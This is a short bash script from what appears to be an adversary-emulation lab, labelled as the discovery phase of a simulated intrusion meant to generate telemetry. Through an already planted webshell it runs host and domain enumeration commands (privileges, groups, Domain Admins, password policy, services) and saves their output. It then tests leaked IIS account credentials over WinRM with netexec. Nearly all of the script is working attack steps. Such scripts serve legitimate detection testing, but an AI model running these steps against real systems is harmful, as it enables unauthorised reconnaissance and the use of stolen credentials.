#!/bin/bash
#
# Phase 3 - Discovery (MITRE TA0007)
#
# Run host/domain enumeration through the webshell (as the IIS app pool
# identity), then confirm the leaked iis_user credentials work over WinRM.
# Generates process-creation + remote-logon telemetry on srv01.
#
# Env (from run.sh): WEB_HOST, WEB_IP, IIS_USER, IIS_PASS, DOMAIN, OUT.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

WEB_HOST="${WEB_HOST:-${1:-}}"
if [ -z "$WEB_HOST" ] || [ -z "$(ws_name)" ]; then
    err "need WEB_HOST and an uploaded webshell (run initial_access first)"
    exit 1
fi

step "host / domain enumeration via webshell"
for cmd in \
    "whoami" \
    "whoami /priv" \
    "whoami /groups" \
    "hostname" \
    "ipconfig /all" \
    "systeminfo" \
    "net user" \
    "net localgroup administrators" \
    "net group \"Domain Admins\" /domain" \
    "net accounts /domain" \
    "tasklist /svc"
do
    ws "$cmd" > "$OUT/disc_$(echo "$cmd" | tr -cd '[:alnum:]' | cut -c1-24).txt"
done

step "validating leaked iis_user credentials over WinRM"
# netexec marks working creds with [+]; a Pwn3d! means admin.
run nxc winrm "${WEB_IP:-$WEB_HOST}" -u "$IIS_USER" -p "$IIS_PASS" \
    -d "${DOMAIN}" -x "whoami /all"

log "discovery output saved under $OUT/disc_*.txt"
